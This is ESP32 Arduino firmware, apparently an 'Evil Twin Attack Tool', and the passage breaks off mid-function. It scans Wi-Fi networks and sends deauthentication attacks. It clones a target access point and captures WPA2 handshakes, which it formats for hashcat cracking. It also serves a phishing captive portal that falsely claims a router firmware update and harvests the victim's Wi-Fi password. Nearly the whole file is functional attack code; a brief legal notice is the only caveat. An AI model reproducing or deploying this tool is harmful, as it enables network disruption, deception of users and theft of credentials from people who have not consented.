#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include "esp_event.h"

String bytesToStr(const uint8_t* b, uint32_t size);
void performScan();

typedef struct {
  String ssid;
  uint8_t ch;
  uint8_t bssid[6];
} _Network;

_Network _networks[16];
_Network _selectedNetwork;
int networkCount = 0;

enum AttackMode {
  MODE_HANDSHAKE,
  MODE_CAPTIVE_PORTAL
};

AttackMode current_mode = MODE_HANDSHAKE;
bool evil_twin_active = false;
bool deauthing_active = false;
bool deauth_only_mode = false;  // New: for deauth-only attacks
String evil_twin_password = "";
String captured_password = "";

#define CONTROL_SSID "ESP_Control"
#define CONTROL_PASSWORD "esp32pass"

const byte DNS_PORT = 53;
DNSServer dnsServer;
WebServer webServer(80);
WebServer controlServer(8080);  // Separate server for control interface

typedef struct {
  uint8_t client_mac[6];
  uint8_t ap_mac[6];
  uint8_t anonce[32];
  uint8_t snonce[32];
  uint8_t mic[16];
  uint8_t eapol_m2[256];
  int eapol_m2_len;
  bool has_m1;
  bool has_m2;
  bool has_m3;
  bool has_m4;
} HandshakeData;

HandshakeData currentHandshake;

void clearArray() {
  for (int i = 0; i < 16; i++) {
    _Network _network;
    _networks[i] = _network;
  }
  networkCount = 0;
}

void resetHandshake() {
  memset(&currentHandshake, 0, sizeof(HandshakeData));
}

String getCaptivePortalHTML() {
  String html = "<!DOCTYPE html><html><head>";
  html += "<meta name='viewport' content='width=device-width,initial-scale=1'>";
  html += "<meta charset='UTF-8'>";
  html += "<title>Router Configuration - " + _selectedNetwork.ssid + "</title>";
  html += "<style>";
  html += "* { margin: 0; padding: 0; box-sizing: border-box; }";
  html += "body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, 'Helvetica Neue', Arial, sans-serif; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); min-height: 100vh; display: flex; justify-content: center; align-items: center; padding: 20px; }";
  html += ".container { background: white; border-radius: 16px; box-shadow: 0 20px 60px rgba(0,0,0,0.3); max-width: 440px; width: 100%; overflow: hidden; }";
  html += ".header { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); padding: 32px 24px; text-align: center; color: white; }";
  html += ".header h1 { font-size: 24px; font-weight: 600; margin-bottom: 8px; }";
  html += ".header p { font-size: 14px; opacity: 0.95; }";
  html += ".content { padding: 32px 24px; }";
  html += ".notice { background: #fff3cd; border-left: 4px solid #ffc107; padding: 16px; margin-bottom: 24px; border-radius: 4px; }";
  html += ".notice-title { font-weight: 600; color: #856404; margin-bottom: 8px; font-size: 15px; display: flex; align-items: center; }";
  html += ".notice-title::before { content: '⚠️'; margin-right: 8px; font-size: 18px; }";
  html += ".notice-text { color: #856404; font-size: 14px; line-height: 1.6; }";
  html += ".info-box { background: #e3f2fd; border-left: 4px solid #2196f3; padding: 16px; margin-bottom: 24px; border-radius: 4px; }";
  html += ".info-box p { color: #1565c0; font-size: 14px; line-height: 1.6; margin-bottom: 8px; }";
  html += ".info-box p:last-child { margin-bottom: 0; }";
  html += ".network-name { font-weight: 600; color: #667eea; }";
  html += ".form-group { margin-bottom: 24px; }";
  html += "label { display: block; margin-bottom: 8px; color: #333; font-weight: 600; font-size: 14px; }";
  html += "input[type=password] { width: 100%; padding: 14px 16px; border: 2px solid #e0e0e0; border-radius: 8px; font-size: 16px; transition: all 0.3s; }";
  html += "input[type=password]:focus { outline: none; border-color: #667eea; box-shadow: 0 0 0 3px rgba(102,126,234,0.1); }";
  html += "button { width: 100%; padding: 14px; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; cursor: pointer; transition: transform 0.2s, box-shadow 0.2s; }";
  html += "button:hover { transform: translateY(-2px); box-shadow: 0 8px 16px rgba(102,126,234,0.3); }";
  html += "button:active { transform: translateY(0); }";
  html += ".footer { padding: 16px 24px; background: #f5f5f5; text-align: center; font-size: 12px; color: #666; }";
  html += "</style></head><body>";
  html += "<div class='container'>";
  html += "<div class='header'>";
  html += "<h1>🔒 Router Configuration</h1>";
  html += "<p>Firmware Update Required</p>";
  html += "</div>";
  html += "<div class='content'>";
  html += "<div class='notice'>";
  html += "<div class='notice-title'>Modem Update Required</div>";
  html += "<div class='notice-text'>A critical firmware update has been installed on your router <span class='network-name'>" + _selectedNetwork.ssid + "</span>. To complete the update and restore your connection, please re-enter your WiFi password.</div>";
  html += "</div>";
  html += "<div class='info-box'>";
  html += "<p><strong>Why is this needed?</strong></p>";
  html += "<p>The security update requires re-authentication of all connected devices to ensure network integrity and protection.</p>";
  html += "</div>";
  html += "<form action='/verify' method='POST'>";
  html += "<div class='form-group'>";
  html += "<label for='password'>Network Password</label>";
  html += "<input type='password' id='password' name='password' placeholder='Enter your WiFi password' required minlength='8' autofocus>";
  html += "</div>";
  html += "<button type='submit'>Verify & Continue</button>";
  html += "</form>";
  html += "</div>";
  html += "<div class='footer'>";
  html += "Secure connection • " + _selectedNetwork.ssid;
  html += "</div>";
  html += "</div></body></html>";
  return html;
}

void handleCaptivePortal() {
  webServer.send(200, "text/html", getCaptivePortalHTML());
}

void handleVerify() {
  if (webServer.hasArg("password")) {
    captured_password = webServer.arg("password");
    
    Serial.println("\n╔════════════════════════════════════════╗");
    Serial.println("║     PASSWORD CAPTURED FROM PORTAL!    ║");
    Serial.println("╚════════════════════════════════════════╝");
    Serial.print("Network:  ");
    Serial.println(_selectedNetwork.ssid);
    Serial.print("Password: ");
    Serial.println(captured_password);
    Serial.println("════════════════════════════════════════\n");
    
    String html = "<!DOCTYPE html><html><head>";
    html += "<meta name='viewport' content='width=device-width,initial-scale=1'>";
    html += "<style>body{font-family:Arial;background:#f0f0f0;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}";
    html += ".container{background:white;padding:30px;border-radius:10px;text-align:center;max-width:400px}";
    html += "h1{color:#28a745;margin-bottom:15px}";
    html += "p{color:#666;font-size:16px}</style></head><body>";
    html += "<div class='container'><h1>✓ Connected Successfully</h1>";
    html += "<p>Your connection has been restored.</p></div></body></html>";
    webServer.send(200, "text/html", html);
    
    delay(2000);
    Serial.println(">>> AUTO-STOPPING ATTACK <<<");
    Serial.println("Password captured successfully!\n");
    
    evil_twin_active = false;
    deauthing_active = false;
    
    dnsServer.stop();
    webServer.stop();
    controlServer.stop();
    
    WiFi.softAPdisconnect(true);
    delay(200);
    
    WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
    WiFi.softAP(CONTROL_SSID, CONTROL_PASSWORD);
    
    delay(500);
    controlServer.begin();
    
    Serial.println("✓ Attack stopped automatically");
    Serial.println("✓ Back to control mode\n");
  } else {
    webServer.send(200, "text/html", getCaptivePortalHTML());
  }
}

void outputHashcatFormat() {
  Serial.println("\n╔════════════════════════════════════════╗");
  Serial.println("║      HASHCAT HC22000 FORMAT           ║");
  Serial.println("╚════════════════════════════════════════╝");
  Serial.println("\nCopy the line below:\n");
  
  Serial.print("WPA*02*");
  for(int i = 0; i < 16; i++) {
    if(currentHandshake.mic[i] < 0x10) Serial.print("0");
    Serial.print(currentHandshake.mic[i], HEX);
  }
  Serial.print("*");
  for(int i = 0; i < 6; i++) {
    if(currentHandshake.ap_mac[i] < 0x10) Serial.print("0");
    Serial.print(currentHandshake.ap_mac[i], HEX);
  }
  Serial.print("*");
  for(int i = 0; i < 6; i++) {
    if(currentHandshake.client_mac[i] < 0x10) Serial.print("0");
    Serial.print(currentHandshake.client_mac[i], HEX);
  }
  Serial.print("*");
  for(int i = 0; i < _selectedNetwork.ssid.length(); i++) {
    if(_selectedNetwork.ssid[i] < 0x10) Serial.print("0");
    Serial.print((uint8_t)_selectedNetwork.ssid[i], HEX);
  }
  Serial.print("*");
  for(int i = 0; i < 32; i++) {
    if(currentHandshake.anonce[i] < 0x10) Serial.print("0");
    Serial.print(currentHandshake.anonce[i], HEX);
  }
  Serial.print("*");
  for(int i = 0; i < currentHandshake.eapol_m2_len && i < 256; i++) {
    if(currentHandshake.eapol_m2[i] < 0x10) Serial.print("0");
    Serial.print(currentHandshake.eapol_m2[i], HEX);
  }
  Serial.print("*");
  for(int i = 0; i < 32; i++) {
    if(currentHandshake.snonce[i] < 0x10) Serial.print("0");
    Serial.print(currentHandshake.snonce[i], HEX);
  }
  
  Serial.println("\n\nRun: hashcat -m 22000 hash.hc22000 wordlist.txt\n");
}

void WiFiEvent(WiFiEvent_t event, WiFiEventInfo_t info) {
  switch(event) {
    case ARDUINO_EVENT_WIFI_AP_STACONNECTED:
      Serial.println("\n!!! CLIENT CONNECTED !!!");
      Serial.print("MAC: ");
      for(int i = 0; i < 6; i++) {
        if(info.wifi_ap_staconnected.mac[i] < 0x10) Serial.print("0");
        Serial.print(info.wifi_ap_staconnected.mac[i], HEX);
        if(i < 5) Serial.print(":");
      }
      Serial.println("\n");
      resetHandshake();
      memcpy(currentHandshake.client_mac, info.wifi_ap_staconnected.mac, 6);
      break;
      
    case ARDUINO_EVENT_WIFI_AP_STADISCONNECTED:
      Serial.println("Client disconnected");
      break;
  }
}

void wifi_sniffer_packet_handler(void* buff, wifi_promiscuous_pkt_type_t type) {
  if (!evil_twin_active || current_mode != MODE_HANDSHAKE) return;
  
  const wifi_promiscuous_pkt_t *ppkt = (wifi_promiscuous_pkt_t *)buff;
  const uint8_t *payload = ppkt->payload;
  int len = ppkt->rx_ctrl.sig_len;

  if (len < 100) return;

  if (payload[30] == 0x88 && payload[31] == 0x8e) {
    Serial.println("\n╔════════════════════════════════════════╗");
    Serial.println("║     EAPOL HANDSHAKE PACKET FOUND!     ║");
    Serial.println("╚════════════════════════════════════════╝");
    
    uint8_t receiver[6], sender[6], bssid[6];
    memcpy(receiver, &payload[4], 6);
    memcpy(sender, &payload[10], 6);
    memcpy(bssid, &payload[16], 6);
    
    if (len > 97) {
      uint8_t keyInfo = payload[97];
      
      if (keyInfo & 0x08) {
        if (!currentHandshake.has_m1) {
          currentHandshake.has_m1 = true;
          memcpy(currentHandshake.ap_mac, sender, 6);
          if (len > 83) memcpy(currentHandshake.anonce, &payload[51], 32);
          Serial.println("✓ Message 1");
        } else if (!currentHandshake.has_m3) {
          currentHandshake.has_m3 = true;
          Serial.println("✓ Message 3");
        }
      } else {
        if (!currentHandshake.has_m2) {
          currentHandshake.has_m2 = true;
          memcpy(currentHandshake.client_mac, sender, 6);
          if (len > 83) memcpy(currentHandshake.snonce, &payload[51], 32);
          if (len > 93) memcpy(currentHandshake.mic, &payload[77], 16);
          int eapol_start = 34;
          currentHandshake.eapol_m2_len = min(len - eapol_start, 256);
          memcpy(currentHandshake.eapol_m2, &payload[eapol_start], currentHandshake.eapol_m2_len);
          Serial.println("✓ Message 2");
        } else if (!currentHandshake.has_m4) {
          currentHandshake.has_m4 = true;
          Serial.println("✓ Message 4");
        }
      }
      
      if (currentHandshake.has_m1 && currentHandshake.has_m2 && 
          currentHandshake.has_m3 && currentHandshake.has_m4) {
        Serial.println("\n╔════════════════════════════════════════╗");
        Serial.println("║  ✓✓✓ COMPLETE HANDSHAKE CAPTURED! ✓✓✓ ║");
        Serial.println("╚════════════════════════════════════════╝\n");
        
        outputHashcatFormat();
        
        delay(2000);
        Serial.println(">>> AUTO-STOPPING ATTACK <<<\n");
        
        evil_twin_active = false;
        deauthing_active = false;
        esp_wifi_set_promiscuous(false);
        controlServer.stop();
        WiFi.softAPdisconnect(true);
        delay(200);
        
        WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
        WiFi.softAP(CONTROL_SSID, CONTROL_PASSWORD);
        
        delay(500);
        controlServer.begin();
        
        Serial.println("✓ Attack stopped\n");
        
        resetHandshake();
        return;
      }
    }
  }
}

void printMenu() {
  Serial.println("\n========================================");
  Serial.println("  ESP32 Evil Twin Attack Tool");
  Serial.println("========================================");
  Serial.println("Commands:");
  Serial.println("  scan                - Scan networks");
  Serial.println("  list                - List networks");
  Serial.println("  select <n>          - Select network");
  Serial.println("  mode handshake      - Handshake mode");
  Serial.println("  mode portal         - Portal mode");
  Serial.println("  start               - Start attack (default pass)");
  Serial.println("  start <password>    - Start with custom password");
  Serial.println("  stop                - Stop attack");
  Serial.println("  status              - Show status");
  Serial.println("  help                - Show menu");
  Serial.println("========================================");
  Serial.println("Default fake AP password: 123456789");
  Serial.println("========================================\n");
}

void printStatus() {
  Serial.println("\n--- Status ---");
  Serial.print("Mode: ");
  Serial.println(current_mode == MODE_HANDSHAKE ? "HANDSHAKE" : "PORTAL");
  Serial.print("Network: ");
  Serial.println(_selectedNetwork.ssid != "" ? _selectedNetwork.ssid : "None");
  Serial.print("Attack: ");
  Serial.println(evil_twin_active ? "ACTIVE" : "INACTIVE");
  Serial.println("--------------\n");
}

String getControlHTML() {
  String html = "<!DOCTYPE html><html><head>";
  html += "<meta name='viewport' content='width=device-width,initial-scale=1'>";
  html += "<meta charset='UTF-8'>";
  html += "<title>ESP32 Control Panel</title>";
  html += "<style>";
  html += "* { margin: 0; padding: 0; box-sizing: border-box; }";
  html += "body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); min-height: 100vh; padding: 20px; }";
  html += ".container { max-width: 900px; margin: 0 auto; }";
  html += ".header { background: white; border-radius: 12px; padding: 24px; margin-bottom: 20px; box-shadow: 0 4px 6px rgba(0,0,0,0.1); }";
  html += ".header h1 { color: #667eea; font-size: 28px; margin-bottom: 8px; }";
  html += ".header p { color: #666; font-size: 14px; }";
  html += ".status-box { background: white; border-radius: 12px; padding: 20px; margin-bottom: 20px; box-shadow: 0 4px 6px rgba(0,0,0,0.1); }";
  html += ".status-box h2 { color: #333; font-size: 18px; margin-bottom: 16px; border-bottom: 2px solid #667eea; padding-bottom: 8px; }";
  html += ".status-item { display: flex; justify-content: space-between; padding: 10px 0; border-bottom: 1px solid #eee; }";
  html += ".status-item:last-child { border-bottom: none; }";
  html += ".status-label { color: #666; font-weight: 600; }";
  html += ".status-value { color: #333; font-weight: 500; }";
  html += ".status-active { color: #28a745; font-weight: bold; }";
  html += ".status-inactive { color: #dc3545; font-weight: bold; }";
  html += ".card { background: white; border-radius: 12px; padding: 20px; margin-bottom: 20px; box-shadow: 0 4px 6px rgba(0,0,0,0.1); }";
  html += ".card h2 { color: #333; font-size: 18px; margin-bottom: 16px; border-bottom: 2px solid #667eea; padding-bottom: 8px; }";
  html += ".btn { padding: 12px 24px; border: none; border-radius: 8px; font-size: 14px; font-weight: 600; cursor: pointer; transition: all 0.3s; margin: 5px; text-decoration: none; display: inline-block; }";
  html += ".btn-primary { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; }";
  html += ".btn-primary:hover { transform: translateY(-2px); box-shadow: 0 4px 12px rgba(102,126,234,0.4); }";
  html += ".btn-success { background: #28a745; color: white; }";
  html += ".btn-success:hover { background: #218838; transform: translateY(-2px); }";
  html += ".btn-danger { background: #dc3545; color: white; }";
  html += ".btn-danger:hover { background: #c82333; transform: translateY(-2px); }";
  html += ".btn-secondary { background: #6c757d; color: white; }";
  html += ".btn-secondary:hover { background: #5a6268; transform: translateY(-2px); }";
  html += ".network-list { max-height: 400px; overflow-y: auto; }";
  html += ".network-item { padding: 12px; margin: 8px 0; background: #f8f9fa; border-radius: 8px; display: flex; justify-content: space-between; align-items: center; }";
  html += ".network-item:hover { background: #e9ecef; }";
  html += ".network-info { flex: 1; }";
  html += ".network-name { font-weight: 600; color: #333; margin-bottom: 4px; }";
  html += ".network-details { font-size: 12px; color: #666; }";
  html += ".form-group { margin-bottom: 16px; }";
  html += ".form-group label { display: block; margin-bottom: 8px; color: #333; font-weight: 600; font-size: 14px; }";
  html += ".form-group input, .form-group select { width: 100%; padding: 10px; border: 2px solid #e0e0e0; border-radius: 8px; font-size: 14px; }";
  html += ".form-group input:focus, .form-group select:focus { outline: none; border-color: #667eea; }";
  html += ".mode-selector { display: flex; gap: 10px; margin-bottom: 16px; }";
  html += ".mode-btn { flex: 1; padding: 12px; border: 2px solid #667eea; background: white; color: #667eea; border-radius: 8px; cursor: pointer; font-weight: 600; transition: all 0.3s; }";
  html += ".mode-btn.active { background: #667eea; color: white; }";
  html += ".alert { padding: 12px 16px; border-radius: 8px; margin-bottom: 16px; }";
  html += ".alert-info { background: #d1ecf1; color: #0c5460; border-left: 4px solid #17a2b8; }";
  html += ".alert-success { background: #d4edda; color: #155724; border-left: 4px solid #28a745; }";
  html += ".alert-warning { background: #fff3cd; color: #856404; border-left: 4px solid #ffc107; }";
  html += "</style>";
  html += "<script>";
  html += "function selectNetwork(idx) {";
  html += "  fetch('/api/select?id=' + idx).then(r => r.text()).then(d => { alert(d); location.reload(); });";
  html += "}";
  html += "function setMode(mode) {";
  html += "  fetch('/api/mode?type=' + mode).then(r => r.text()).then(d => { alert(d); location.reload(); });";
  html += "}";
  html += "function startDeauthOnly() {";
  html += "  if (confirm('Start deauth-only attack on this network?')) {";
  html += "    fetch('/api/start_deauth').then(r => r.text()).then(d => { alert(d); location.reload(); });";
  html += "  }";
  html += "}";
  html += "function startEvilTwin() {";
  html += "  var pass = document.getElementById('attack_pass').value;";
  html += "  var deauth = document.getElementById('enable_deauth').checked ? '1' : '0';";
  html += "  fetch('/api/start?pass=' + encodeURIComponent(pass) + '&deauth=' + deauth).then(r => r.text()).then(d => { alert(d); setTimeout(() => location.reload(), 2000); });";
  html += "}";
  html += "function stopAttack() {";
  html += "  fetch('/api/stop').then(r => r.text()).then(d => { alert(d); location.reload(); });";
  html += "}";
  html += "function scanNetworks() {";
  html += "  alert('Scanning... This may take a few seconds'); fetch('/api/scan').then(r => r.text()).then(d => { alert(d); location.reload(); });";
  html += "}";
  html += "setInterval(() => { fetch('/api/status').then(r => r.json()).then(d => {";
  html += "  document.getElementById('status_mode').textContent = d.mode;";
  html += "  document.getElementById('status_network').textContent = d.network;";
  html += "  document.getElementById('status_attack').textContent = d.attack;";
  html += "  document.getElementById('status_attack').className = d.attack === 'ACTIVE' ? 'status-value status-active' : 'status-value status-inactive';";
  html += "}); }, 2000);";
  html += "</script>";
  html += "</head><body>";
  html += "<div class='container'>";
  
  html += "<div class='header'>";
  html += "<h1>🛡️ ESP32 Control Panel</h1>";
  html += "<p>WiFi Security Testing Tool</p>";
  html += "</div>";
  
  html += "<div class='status-box'>";
  html += "<h2>📊 Current Status</h2>";
  html += "<div class='status-item'><span class='status-label'>Mode:</span><span class='status-value' id='status_mode'>";
  html += current_mode == MODE_HANDSHAKE ? "HANDSHAKE" : "PORTAL";
  html += "</span></div>";
  html += "<div class='status-item'><span class='status-label'>Target Network:</span><span class='status-value' id='status_network'>";
  html += _selectedNetwork.ssid != "" ? _selectedNetwork.ssid : "None";
  html += "</span></div>";
  html += "<div class='status-item'><span class='status-label'>Attack Status:</span><span class='status-value ";
  html += evil_twin_active ? "status-active" : "status-inactive";
  html += "' id='status_attack'>";
  html += evil_twin_active ? "ACTIVE" : "INACTIVE";
  html += "</span></div>";
  html += "</div>";
  
  if (captured_password != "") {
    html += "<div class='alert alert-success'>";
    html += "<strong>✓ Password Captured!</strong><br>";
    html += "Network: " + _selectedNetwork.ssid + "<br>";
    html += "Password: <strong>" + captured_password + "</strong>";
    html += "</div>";
  }
  
  html += "<div class='card'>";
  html += "<h2>📡 Available Networks</h2>";
  html += "<button class='btn btn-primary' onclick='scanNetworks()'>🔄 Scan Networks</button>";
  html += "<div class='network-list'>";
  if (networkCount == 0) {
    html += "<p style='color: #666; padding: 20px; text-align: center;'>No networks found. Click 'Scan Networks' to start.</p>";
  } else {
    for (int i = 0; i < networkCount; i++) {
      html += "<div class='network-item'>";
      html += "<div class='network-info'>";
      html += "<div class='network-name'>" + _networks[i].ssid + "</div>";
      html += "<div class='network-details'>Channel: " + String(_networks[i].ch) + " | BSSID: " + bytesToStr(_networks[i].bssid, 6) + "</div>";
      html += "</div>";
      html += "<button class='btn btn-secondary' onclick='selectNetwork(" + String(i) + ")'>Select</button>";
      html += "</div>";
    }
  }
  html += "</div>";
  html += "</div>";
  
  html += "<div class='card'>";
  html += "<h2>⚙️ Attack Configuration</h2>";
  
  if (_selectedNetwork.ssid == "") {
    html += "<div class='alert alert-info'>Please select a target network first.</div>";
  } else {
    html += "<div class='alert alert-warning'><strong>Target:</strong> " + _selectedNetwork.ssid + " (Channel: " + String(_selectedNetwork.ch) + ")</div>";
    
    if (!evil_twin_active && !deauth_only_mode) {
      html += "<div class='alert alert-info'>";
      html += "<strong>⚠️ Attack Options:</strong><br>";
      html += "<strong>Deauth Only:</strong> Disconnects clients from the target network continuously.<br>";
      html += "<strong>Evil Twin:</strong> Creates a fake AP with the same name. When you start an evil twin attack, you'll be disconnected and need to reconnect to the fake network.";
      html += "</div>";
      
      html += "<h3 style='margin: 20px 0 10px 0; color: #333;'>🔴 Deauth Only Attack</h3>";
      html += "<p style='color: #666; margin-bottom: 10px;'>Continuously disconnect clients from the target network without creating a fake AP.</p>";
      html += "<button class='btn btn-danger' onclick='startDeauthOnly()'>⚡ Start Deauth Only</button>";
      
      html += "<hr style='margin: 20px 0; border: none; border-top: 2px solid #eee;'>";
      
      html += "<h3 style='margin: 20px 0 10px 0; color: #333;'>👥 Evil Twin Attack</h3>";
      html += "<p style='color: #666; margin-bottom: 10px;'>Create a fake AP and capture handshakes or passwords.</p>";
      
      html += "<div class='form-group'>";
      html += "<label>Attack Mode:</label>";
      html += "<div class='mode-selector'>";
      html += "<button class='mode-btn " + String(current_mode == MODE_HANDSHAKE ? "active" : "") + "' onclick='setMode(\"handshake\")'>🔐 Handshake Capture</button>";
      html += "<button class='mode-btn " + String(current_mode == MODE_CAPTIVE_PORTAL ? "active" : "") + "' onclick='setMode(\"portal\")'>🌐 Captive Portal</button>";
      html += "</div>";
      html += "</div>";
      
      html += "<div class='form-group'>";
      html += "<label>Fake AP Password (min 8 chars):</label>";
      html += "<input type='text' id='attack_pass' value='123456789' placeholder='Enter password for fake AP'>";
      html += "</div>";
      
      html += "<div class='form-group'>";
      html += "<label style='display: flex; align-items: center;'>";
      html += "<input type='checkbox' id='enable_deauth' checked style='width: auto; margin-right: 8px;'>";
      html += "Enable deauth with Evil Twin";
      html += "</label>";
      html += "</div>";
      
      html += "<button class='btn btn-success' onclick='startEvilTwin()'>▶️ Start Evil Twin</button>";
      
    } else if (deauth_only_mode) {
      html += "<div class='alert alert-success'><strong>✓ Deauth Attack Running!</strong><br>Continuously sending deauth packets to: " + _selectedNetwork.ssid + "</div>";
      html += "<button class='btn btn-danger' onclick='stopAttack()'>⏹️ Stop Deauth</button>";
      
    } else if (evil_twin_active) {
      html += "<div class='alert alert-success'><strong>✓ Evil Twin Active!</strong><br>Network: " + _selectedNetwork.ssid + "<br>Mode: " + String(current_mode == MODE_HANDSHAKE ? "Handshake Capture" : "Captive Portal") + "</div>";
      html += "<button class='btn btn-danger' onclick='stopAttack()'>⏹️ Stop Evil Twin</button>";
    }
  }
  
  html += "</div>";
  
  html += "<div class='card'>";
  html += "<h2>ℹ️ Information</h2>";
  html += "<p style='color: #666; line-height: 1.6;'>";
  html += "<strong>Deauth Only:</strong> Sends deauthentication packets to disconnect clients from the target network. No fake AP is created.<br><br>";
  html += "<strong>Handshake Mode:</strong> Creates a fake AP and captures WPA2 handshake for offline cracking with Hashcat.<br>";
  html += "<strong>Portal Mode:</strong> Creates a fake AP with a login page to capture passwords directly.<br><br>";
  html += "<strong>⚠️ Legal Notice:</strong> Only use on networks you own or have permission to test.";
  html += "</p>";
  html += "</div>";
  
  html += "</div>";
  html += "</body></html>";
  return html;
}

void handleControlPanel() {
  controlServer.send(200, "text/html", getControlHTML());
}

void handleAPIStatus() {
  String json = "{";
  json += "\"mode\":\"" + String(current_mode == MODE_HANDSHAKE ? "HANDSHAKE" : "PORTAL") + "\",";
  json += "\"network\":\"" + String(_selectedNetwork.ssid != "" ? _selectedNetwork.ssid : "None") + "\",";
  json += "\"attack\":\"" + String((evil_twin_active || deauth_only_mode) ? "ACTIVE" : "INACTIVE") + "\"";
  json += "}";
  controlServer.send(200, "application/json", json);
}

void handleAPIDeauthOnly() {
  if (_selectedNetwork.ssid == "") {
    controlServer.send(400, "text/plain", "Error: Select a network first!");
    return;
  }
  
  if (evil_twin_active || deauth_only_mode) {
    controlServer.send(400, "text/plain", "Attack already running!");
    return;
  }
  
  Serial.println("\n>>> STARTING DEAUTH-ONLY ATTACK <<<");
  Serial.print("Target: ");
  Serial.println(_selectedNetwork.ssid);
  Serial.print("Channel: ");
  Serial.println(_selectedNetwork.ch);
  Serial.print("BSSID: ");
  Serial.println(bytesToStr(_selectedNetwork.bssid, 6));
  
  deauth_only_mode = true;
  deauthing_active = true;
  
  // Prepare STA interface for raw packet injection
  WiFi.mode(WIFI_AP_STA);
  WiFi.begin("");  // Initialize STA in idle state (required for raw TX)
  delay(100);
  
  // Set channel and enable promiscuous mode (required for raw frame injection)
  esp_wifi_set_channel(_selectedNetwork.ch, WIFI_SECOND_CHAN_NONE);
  delay(50);
  esp_wifi_set_promiscuous(true);
  
  Serial.println("✓ Deauth-only mode active");
  Serial.println("✓ STA interface initialized");
  Serial.println("✓ Promiscuous mode enabled");
  Serial.println("✓ Sending deauth packets...\n");
  
  controlServer.send(200, "text/plain", "Deauth-only attack started on: " + _selectedNetwork.ssid);
}

void handleAPIScan() {
  performScan();
  controlServer.send(200, "text/plain", "Scan complete! Found " + String(networkCount) + " networks.");
}

void handleAPISelect() {
  if (controlServer.hasArg("id")) {
    int index = controlServer.arg("id").toInt();
    if (index >= 0 && index < networkCount) {
      _selectedNetwork = _networks[index];
      resetHandshake();
      controlServer.send(200, "text/plain", "Selected: " + _selectedNetwork.ssid);
    } else {
      controlServer.send(400, "text/plain", "Invalid network index!");
    }
  } else {
    controlServer.send(400, "text/plain", "Missing network ID!");
  }
}

void handleAPIMode() {
  if (controlServer.hasArg("type")) {
    String mode = controlServer.arg("type");
    if (mode == "handshake") {
      current_mode = MODE_HANDSHAKE;
      controlServer.send(200, "text/plain", "Mode set to: HANDSHAKE CAPTURE");
    } else if (mode == "portal") {
      current_mode = MODE_CAPTIVE_PORTAL;
      controlServer.send(200, "text/plain", "Mode set to: CAPTIVE PORTAL");
    } else {
      controlServer.send(400, "text/plain", "Invalid mode!");
    }
  } else {
    controlServer.send(400, "text/plain", "Missing mode type!");
  }
}

void handleAPIStart() {
  if (_selectedNetwork.ssid == "") {
    controlServer.send(400, "text/plain", "Error: Select a network first!");
    return;
  }
  
  if (evil_twin_active || deauth_only_mode) {
    controlServer.send(400, "text/plain", "Attack already running!");
    return;
  }
  
  if (controlServer.hasArg("pass")) {
    evil_twin_password = controlServer.arg("pass");
  } else {
    evil_twin_password = "123456789";
  }
  
  if (evil_twin_password.length() < 8) {
    controlServer.send(400, "text/plain", "Error: Password must be at least 8 characters!");
    return;
  }
  
  // Check if deauth should be enabled
  bool enable_deauth = true;
  if (controlServer.hasArg("deauth")) {
    enable_deauth = (controlServer.arg("deauth") == "1");
  }
  
  Serial.println("\n>>> STARTING EVIL TWIN ATTACK (via Web) <<<");
  Serial.print("Mode: ");
  Serial.println(current_mode == MODE_HANDSHAKE ? "HANDSHAKE" : "PORTAL");
  Serial.print("Target: ");
  Serial.println(_selectedNetwork.ssid);
  Serial.print("Channel: ");
  Serial.println(_selectedNetwork.ch);
  Serial.print("Fake AP Password: ");
  Serial.println(evil_twin_password);
  Serial.print("Deauth Enabled: ");
  Serial.println(enable_deauth ? "YES" : "NO");
  
  // Send response before changing network
  controlServer.send(200, "text/plain", "Evil Twin starting! Reconnect to: " + _selectedNetwork.ssid + " (password: " + evil_twin_password + ") then go to http://192.168.4.1:8080");
  
  delay(1000); // Give time for response to send
  
  // Mark as active
  evil_twin_active = true;
  deauthing_active = enable_deauth;
  resetHandshake();
  captured_password = "";
  
  // Stop everything first
  controlServer.stop();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
  delay(500);
  
  // Restart in AP+STA mode
  WiFi.mode(WIFI_AP_STA);
  delay(200);
  
  // Initialize STA interface for deauth (even if deauth is disabled, needed for raw TX)
  WiFi.begin("");  // Initialize STA in idle state
  delay(100);
  
  // Configure and start evil twin AP
  WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
  delay(100);
  
  bool apStarted = WiFi.softAP(_selectedNetwork.ssid.c_str(), evil_twin_password.c_str(), _selectedNetwork.ch, 0, 4);
  
  if (!apStarted) {
    Serial.println("ERROR: Failed to start Evil Twin AP!");
    evil_twin_active = false;
    deauthing_active = false;
    
    // Restart control mode
    WiFi.mode(WIFI_OFF);
    delay(200);
    WiFi.mode(WIFI_AP_STA);
    delay(200);
    WiFi.softAP(CONTROL_SSID, CONTROL_PASSWORD);
    delay(500);
    controlServer.begin();
    return;
  }
  
  Serial.println("✓ Evil Twin AP started: " + _selectedNetwork.ssid);
  Serial.print("✓ AP IP: ");
  Serial.println(WiFi.softAPIP());
  
  delay(500);
  
  // Restart control server on new AP
  controlServer.begin();
  Serial.println("✓ Control panel available at: http://192.168.4.1:8080");
  
  if (current_mode == MODE_HANDSHAKE) {
    // Set channel for monitoring
    esp_wifi_set_channel(_selectedNetwork.ch, WIFI_SECOND_CHAN_NONE);
    delay(100);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&wifi_sniffer_packet_handler);
    Serial.println("✓ Promiscuous mode enabled for handshake capture");
  } else {
    dnsServer.start(DNS_PORT, "*", IPAddress(192, 168, 4, 1));
    webServer.on("/", handleCaptivePortal);
